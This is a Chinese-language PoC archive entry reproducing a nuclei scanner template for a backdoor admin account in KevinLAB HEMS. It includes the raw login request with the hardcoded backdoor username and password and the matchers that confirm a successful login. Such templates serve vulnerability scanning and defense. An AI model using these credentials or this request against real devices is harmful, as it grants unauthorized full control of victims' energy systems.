---
title: 'kevinlab-hems-backdoor: KevinLAB HEMS - Backdoor Detection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: KevinLAB HEMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/kevinlab-hems-backdoor.yaml
biupoc_url: https://poc.biu.life/ti/GqxZ5SRGhNmw5MHesMeapTcDdOGaJQ0yuLdNOeKyC6LR5VxfMdzWxS4unTXuewNixW74JAREH8U6ybkm0W5KuTsmh7zpOrBIJUI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kevinlab-hems-backdoor.yaml
- https://www.exploit-db.com/exploits/50145
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-37292.yaml
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/KevinLAB-BEMS-1.0-backdoor-(CVE-2021-37292).json
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.4
---

# kevinlab-hems-backdoor: KevinLAB HEMS - Backdoor Detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GqxZ5SRGhNmw5MHesMeapTcDdOGaJQ0yuLdNOeKyC6LR5VxfMdzWxS4unTXuewNixW74JAREH8U6ybkm0W5KuTsmh7zpOrBIJUI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：KevinLAB HEMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

KevinLAB HEMS has an undocumented backdoor account and these sets of credentials are never exposed to the end-user and cannot be changed through any normal operation of the solution through the RMI. An attacker could exploit this vulnerability by logging in using the backdoor account with highest privileges for administration and gain full system control. The backdoor user cannot be seen in the users settings in the admin panel and it also uses an undocumented privilege level (admin_pk=1) which allows full availability of the features that the HEMS is offering remotely.

## PoC

```yaml
id: kevinlab-hems-backdoor

info:
  name: KevinLAB HEMS - Backdoor Detection
  author: gy741
  severity: critical
  description: |
    KevinLAB HEMS has an undocumented backdoor account and these sets of credentials are never exposed to the end-user and cannot be changed through any normal operation of the solution through the RMI. An attacker could exploit this vulnerability by logging in using the backdoor account with highest privileges for administration and gain full system control. The backdoor user cannot be seen in the users settings in the admin panel and it also uses an undocumented privilege level (admin_pk=1) which allows full availability of the features that the HEMS is offering remotely.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2021-5654.php
  metadata:
    max-request: 1
  tags: kevinlab,default-login,backdoor,vuln

http:
  - raw:
      - |
        POST /dashboard/proc.php?type=login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        Accept-Encoding: gzip, deflate
        Connection: close

        userid=kevinlab&userpass=kevin003

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<meta http-equiv="refresh" content="0; url=/"></meta>'

      - type: word
        words:
          - '<script> alert'
        negative: true

      - type: word
        part: header
        words:
          - 'PHPSESSID'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a4392cb0f022334859e9a272f03636a1b18d07ddd2cd846540431f69fd74b28402206bda77cc499cc2c194ce22cb34e2ed35c5087ebdc533a3721cc48824d84fdee0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kevinlab-hems-backdoor-kevinlab-hems-backdoor-detection.yaml`](../../pocs/2025/2025_kevinlab-hems-backdoor-kevinlab-hems-backdoor-detection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/kevinlab-hems-backdoor.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kevinlab-hems-backdoor.yaml
- https://www.exploit-db.com/exploits/50145
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-37292.yaml
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/KevinLAB-BEMS-1.0-backdoor-(CVE-2021-37292).json
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.4
